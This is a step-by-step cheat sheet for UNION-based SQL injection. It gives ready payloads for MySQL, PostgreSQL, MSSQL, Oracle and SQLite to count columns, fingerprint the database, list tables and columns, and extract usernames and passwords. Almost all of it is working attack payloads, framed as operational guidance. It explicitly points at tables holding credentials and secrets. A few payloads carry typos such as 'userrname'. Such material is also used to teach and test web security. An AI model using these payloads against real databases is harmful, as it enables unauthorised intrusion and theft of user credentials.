
# In-Band Attack

## Union Attack

Now that you have chosen a UNION-based SQL injection attack, we will assume that you know nothing about the database.

First, find the number of columns returned by the original query and identify which columns can display text on the webpage.

Next, identify the database type, version, and database name.

Finally, find the table names and the column names inside each table.

Note: The number of columns returned by the original query is not necessarily the same as the number of columns inside a database table.

## Find the Data Type and Version

Use `ORDER BY` to find the number of columns, then use a UNION attack to show the version number of the database.

### 1. Find Column Count with ORDER BY

**ALL MAJOR SQL ENGINES SUPPORT THIS METHOD!**

Find the original query's column count; this helps with the UNION attack.

Keep increasing the number until the page changes or breaks.

| Step / Case | Payload |
| :--- | :--- |
| Check column 1 | `ORDER BY 1` |
| Check column 2 | `ORDER BY 2` |
| Check column 3 | `ORDER BY 3` |

Example:

`ORDER BY 1` works  
`ORDER BY 2` works  
`ORDER BY 3` breaks  

Result:

Column count = 2

---

### 2. Find Which Column Displays Text

The payload for UNION would look like this, for example, for a 3-column count:

| Case | Payload |
| :--- | :--- |
| 3 columns baseline | `UNION SELECT NULL,NULL,NULL` |

If it is a two-column count, then we only use two `NULL`s. Add as many `NULL`s as indicated by the column count result:

| Case | Payload |
| :--- | :--- |
| 2 columns baseline | `UNION SELECT NULL,NULL` |

We will keep changing the `NULL` to any word, for example, `test`, and see which one actually works and shows data on the website:

| Test Position | Payload |
| :--- | :--- |
| Column 1 | `UNION SELECT 'test',NULL,NULL` |
| Column 2 | `UNION SELECT NULL,'test',NULL` |
| Column 3 | `UNION SELECT NULL,NULL,'test'` |

Whichever one shows `test` on the page is your visible text column.

Example:

`NULL,'test',NULL`

If `test` appears, column 2 can display text.

Note: **One, multiple, all, or none of the columns may display** `test`.

### Oracle Is Different

Oracle requires `FROM dual`, so:

`UNION SELECT NULL,NULL,NULL FROM dual`

---

## Get Database Version with UNION

If you don't know what database you are working with, get the version number so it shows what DB it is. You should already know, for example:

- Column count = 3
- Data is shown in text column = column 2

Put the version function in column 2.

| Database | Variant / Context | Payload |
| :--- | :--- | :--- |
| MySQL / MariaDB | Standard | `UNION SELECT NULL,@@version,NULL` |
| | Alternative | `UNION SELECT NULL,version(),NULL` |
| PostgreSQL | Standard | `UNION SELECT NULL,version(),NULL` |
| Microsoft SQL Server | Standard | `UNION SELECT NULL,@@version,NULL` |
| Oracle | Standard | `UNION SELECT NULL,banner,NULL FROM v$version` |
| | If `v$version` is blocked, try | `' UNION SELECT NULL,version,NULL FROM product_component_version` |

---

## Find the Table Name

If you have reached this step, I would assume you have 3 things:

1. The original query's column count
2. Which column actually shows data
3. What database you are working with

Now that you have this info, use these payloads to do the attack:

| Database Type | Payload |
| :--- | :--- |
| PostgreSQL / MySQL | `UNION SELECT table_name, NULL FROM information_schema.tables` |
| MS SQL Server | `UNION   SELECT name, NULL FROM sys.tables` |
| Oracle | `UNION SELECT table_name, NULL FROM all_tables` |
| SQLite | `UNION SELECT name, NULL FROM sqlite_master` |

After using that payload, you will possibly find hundreds of tables. You need to find which table has the important info, like usernames and passwords, and then find the **table column names**.

### Look for the "Big Three" in Table Names

You are looking for specific keywords. Scroll through your list and look for:

* **Users / Admins:** `users`, `user_data`, `accounts`, `staff`, `members`.
* **Secrets:** `passwords`, `secrets`, `config`, `credentials`.
* **Business Info:** `products`, `orders`, `transactions`.

Now that you have found which table(s) you will try, you need to see the actual **table column names** inside the table.

**Note:** In these examples, replace `table_name` with the table name you found.

| Database | Payload |
| :--- | :--- |
| 1. PostgreSQL | `UNION SELECT column_name, NULL FROM information_schema.columns WHERE table_name = 'table_name'` |
| 2. MySQL | `UNION SELECT column_name, NULL FROM information_schema.columns WHERE table_name = 'table_name' AND table_schema = database()` |
| 3. Microsoft SQL Server (MSSQL) | `UNION SELECT name, NULL FROM sys.columns WHERE object_id = OBJECT_ID('table_name')` |
| 4. Oracle | `UNION SELECT column_name, NULL FROM all_tab_columns WHERE table_name = 'table_name'` |
| 5. SQLite | `UNION SELECT sql, NULL FROM sqlite_master WHERE type='table' AND name='table_name'` |

---

## Data Extraction (The "Exfiltration" Phase)

In this example, we are trying to find the login info.

**Note:** Replace `users_table` with the table you found and `username` and `passwd` with the table column names you found.

- **Standard:** Two separate columns
- **Combined:** If you want to see both in one slot

### 1. PostgreSQL (Your Current Target)

| Type | Payload |
| :--- | :--- |
| Standard | `UNION SELECT username, passwd FROM users_table` |
| Combined | `UNION SELECT username \|\| ':' \|\| passwd, NULL FROM users_table` |

---

### 2. MySQL

| Type | Payload |
| :--- | :--- |
| Standard | `'UNION SELECT userrname, passwd FROM users_table` |
| Combined | `UNION SELECT CONCAT(username, ':', passwd), NULL FROM users_table` |

---

### 3. Microsoft SQL Server (MSSQL)

| Type | Payload |
| :--- | :--- |
| Standard | `UNION SELECT username, passwd FROM users_table` |
| Combined | `UNION SELECT username + ':' + passwd, NULL FROM users_table` |

---

### 4. Oracle

| Type | Payload |
| :--- | :--- |
| Standard | `UNION SELECT username, passwd FROM users_table` |
| Combined | `UNION SELECT username \|\| ':' \|\| passwd, NULL FROM users_table` |

---

### 5. SQLite

| Type | Payload |
| :--- | :--- |
| Standard | `UNION SELECT username, passwd FROM users_table` |
| Combined | `UNION SELECT username \|\| ':' \|\| passwd, NULL FROM users_table` |
